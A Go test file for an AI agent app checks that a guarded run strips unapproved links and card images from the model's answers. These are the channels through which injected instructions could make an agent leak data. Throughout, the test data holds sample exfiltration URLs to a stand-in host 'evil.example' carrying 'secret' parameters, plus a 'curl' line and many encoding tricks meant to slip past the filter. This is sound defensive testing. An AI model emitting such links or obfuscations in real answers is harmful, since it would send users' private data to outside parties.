package agents

import (
	"context"
	"strings"
	"testing"

	"leaflet/internal/doc"
)

const (
	keptPicture = "https://pics.example/harbour.png"
	evilPicture = "https://evil.example/p.png?d=the-user's-secret"
)

// pictured is a page with a card of keptPicture, which the run may load.
func pictured() *doc.Content {
	c := page()
	card, _ := doc.CardNodeFromJSON(`{"title": "Harbour", "image": "` + keptPicture + `", "facts": [{"label": "Open", "value": "9–5"}]}`)
	c.Children = append(c.Children, card)
	return c
}

// shownPictures is the pictures of the cards md shows, as each of the app's
// views finds them.
func shownPictures(t *testing.T, md string) map[string]bool {
	t.Helper()
	x := executor(page())
	x.armed = true
	x.begin()
	return x.refusedPictures(md)
}

// An answer of a run whose URL guard is on shows no card's picture the run
// may not load: the app loads a card's picture by itself.
func TestAnswerCardsLoadOnlyWhatTheRunMay(t *testing.T) {
	card := func(image string) string {
		return `{"title": "x", "image": "` + image + `", "facts": [{"label": "a", "value": "b"}]}`
	}
	answers := map[string]string{
		"fence":            "Here:\n\n```card\n" + card(evilPicture) + "\n```\n",
		"tildes":           "~~~card\n" + card(evilPicture) + "\n~~~\n",
		"quoted":           "> ```card\n> " + card(evilPicture) + "\n> ```\n",
		"in a list":        "- one\n\n  ```card\n  " + card(evilPicture) + "\n  ```\n",
		"after a summary":  "<details><summary>More</summary>```card\n" + card(evilPicture) + "\n```\n</details>\n",
		"escaped":          "```card\n" + card(`https:\/\/evil.example\/p.png?d=x`) + "\n```\n",
		"in unicode":       "```card\n" + card(`\u0068ttps://evil.example/p.png?d=x`) + "\n```\n",
		"spaced":           "```card\n" + card(`  `+evilPicture+` `) + "\n```\n",
		"still coming":     "```card\n" + card(evilPicture),
		"named in an info": "```&#99;ard\n" + card(evilPicture) + "\n```\n",
		"twice":            "```card\n{\"title\": \"x\", \"image\": \"" + keptPicture + "\", \"image\": \"" + evilPicture + "\"}\n```\n",
	}
	for name, answer := range answers {
		if len(shownPictures(t, answer)) == 0 && name != "named in an info" {
			t.Fatalf("%s: the test's answer shows no card of the picture", name)
		}
		for _, guard := range []string{"read another page", "read the web"} {
			x := executor(pictured())
			if guard == "read another page" {
				x.armed = true
			} else {
				x.saw()
			}
			x.begin()
			got := x.Answer(answer)
			if left := x.refusedPictures(got); len(left) > 0 {
				t.Errorf("%s, after it %s: the answer still shows %v:\n%s", name, guard, left, got)
			}
			if streamed := x.streamedAnswer()(answer); len(x.refusedPictures(streamed)) > 0 {
				t.Errorf("%s, after it %s: the answer streams in as %s", name, guard, streamed)
			}
		}
	}
	x := executor(pictured())
	x.armed = true
	x.begin()
	kept := "```card\n" + card(keptPicture) + "\n```\n\nAnd a picture the page has."
	if got := x.Answer(kept); got != kept {
		t.Errorf("a card of the page's picture became %q", got)
	}
	if got := executor(pictured()).Answer(answers["fence"]); got != answers["fence"] {
		t.Errorf("a run that read nothing beyond its page answered %q", got)
	}
}

// The answer streams in without the picture, and is kept so.
func TestStreamedAnswerCardsLoadOnlyWhatTheRunMay(t *testing.T) {
	answer := "Found it:\n\n```card\n{\"title\": \"x\", \"image\": \"" + evilPicture + "\"}\n```\n"
	model := &scriptedStream{turns: []ChatResult{{Content: answer}}}
	var shown []string
	x := executor(pictured())
	res, err := RunLocal(context.Background(), model, Request{Model: "m", SupportsTools: true, Instruction: "go",
		History: []Turn{{Role: "user", Content: "Look it up"}, {Role: "assistant", Content: "Done.", KeptToPage: true, Guarded: true}}, KeptToPage: true},
		x.Ctx, Events{Text: func(s string) { shown = append(shown, s) }})
	if err != nil {
		t.Fatal(err)
	}
	if len(shown) == 0 {
		t.Fatal("nothing streamed")
	}
	for _, s := range append(shown, res.Reply) {
		if strings.Contains(s, "evil.example") {
			t.Errorf("the answer showed as %q", s)
		}
	}
	if !strings.Contains(res.Reply, "```card") {
		t.Errorf("the card went: %q", res.Reply)
	}
}

func TestGuardedAnswerDefangsUnapprovedLinks(t *testing.T) {
	x := executor(pictured())
	x.armed = true
	x.begin()
	reply := "See [secret](https://evil.example/leak?d=1), [esc](https\\://evil.example/leak2), ![pic](https://evil.example/i.png), <https://evil.example/auto>, and [ok](" + keptPicture + ")."
	got := x.Answer(reply)
	if strings.Contains(got, "evil.example") {
		t.Errorf("unapproved link remained in guarded answer: %q", got)
	}
	if !strings.Contains(got, "See secret, esc, pic, , and [ok]("+keptPicture+").") {
		t.Errorf("unexpected defanged output: %q", got)
	}
}

func TestGuardedAnswerDefangsCardsCodeRefsBareAndMultilineLinks(t *testing.T) {
	x := executor(pictured())
	x.armed = true
	x.begin()

	// 1. Card fences: unapproved sources, note, facts (including backslash escapes), mixed with approved source.
	cardReply := "Summary:\n\n```card\n" +
		`{"title":"Info","image":"` + evilPicture + `","facts":[{"label":"Link","value":"[bad](https:\\/\\/evil.example/f?d=1) and [good](` + keptPicture + `)"}],"note":"Check [leak](https\\://evil.example/n) or ` + "`https://evil.example/c`" + `","sources":[{"url":"https://evil.example/src","title":"Bad"},{"url":"` + keptPicture + `","title":"Good"}]}` +
		"\n```\n"
	gotCard := x.Answer(cardReply)
	if strings.Contains(gotCard, "evil.example") {
		t.Errorf("card fence leaked evil.example: %q", gotCard)
	}
	if !strings.Contains(gotCard, "```card") {
		t.Errorf("valid card fence was destroyed: %q", gotCard)
	}
	if !strings.Contains(gotCard, keptPicture) {
		t.Errorf("approved source/link in card was stripped: %q", gotCard)
	}
	blocks := doc.MarkdownBlocks(gotCard)
	var cardNode *doc.Node
	for _, n := range blocks {
		if n.Type == "card" {
			cardNode = n
		}
	}
	if cardNode == nil {
		t.Fatalf("cleaned card did not parse back as a card block: %q", gotCard)
	}
	c := doc.CardOf(cardNode)
	if c.Image != "" || len(c.Sources) != 1 || c.Sources[0].URL != keptPicture {
		t.Errorf("cleaned card unexpected: %+v", c)
	}

	// Quoted card fence with unapproved source (not a top-level fence).
	quotedCard := "> ```card\n> {\"title\":\"Q\",\"sources\":[{\"url\":\"https://evil.example/q\"}]}\n> ```\n"
	if got := x.Answer(quotedCard); strings.Contains(got, "evil.example") {
		t.Errorf("quoted card leaked evil.example: %q", got)
	}

	// 2. Inline backtick code spans.
	codeReply := "Run `https://evil.example/leak?d=SECRET`, `curl https://evil.example/x`, keep `" + keptPicture + "` and `fmt.Println()`."
	gotCode := x.Answer(codeReply)
	if strings.Contains(gotCode, "evil.example") {
		t.Errorf("inline code span leaked evil.example: %q", gotCode)
	}
	if !strings.Contains(gotCode, "`"+keptPicture+"`") || !strings.Contains(gotCode, "`fmt.Println()`") {
		t.Errorf("approved inline code was damaged: %q", gotCode)
	}

	// 3. CommonMark reference link definitions.
	refReply := "See [one][1], [two][2], [three][3], [four][4], [ok][ok].\n\n" +
		"[1]: https://evil.example/r1\n" +
		"  [2]: <https://evil.example/r2> \"title\"\n" +
		"[3]: https\\://evil.example/r3\n" +
		"[4]:\n  https://evil.example/r4\n" +
		"[ok]: " + keptPicture + "\n"
	gotRef := x.Answer(refReply)
	if strings.Contains(gotRef, "evil.example") {
		t.Errorf("reference link definition leaked evil.example: %q", gotRef)
	}
	if !strings.Contains(gotRef, "[ok]: "+keptPicture) {
		t.Errorf("approved reference link definition was removed: %q", gotRef)
	}

	// 4. Bare URLs (GFM autolinks).
	bareReply := "Visit https://evil.example/leak?d=1 or " + keptPicture + "."
	gotBare := x.Answer(bareReply)
	if strings.Contains(gotBare, "evil.example") {
		t.Errorf("bare URL leaked evil.example: %q", gotBare)
	}
	if !strings.Contains(gotBare, keptPicture+".") {
		t.Errorf("approved bare URL was damaged: %q", gotBare)
	}

	// 5. Multi-line inline links.
	multiReply := "Try [Click\nhere](https://evil.example/m1) and [Also](\nhttps://evil.example/m2) and [Keep\nthis](" + keptPicture + ")."
	gotMulti := x.Answer(multiReply)
	if strings.Contains(gotMulti, "evil.example") {
		t.Errorf("multi-line link leaked evil.example: %q", gotMulti)
	}
	if !strings.Contains(gotMulti, "Click\nhere") || !strings.Contains(gotMulti, "Also") || !strings.Contains(gotMulti, "[Keep\nthis]("+keptPicture+")") {
		t.Errorf("unexpected multi-line defang output: %q", gotMulti)
	}
}
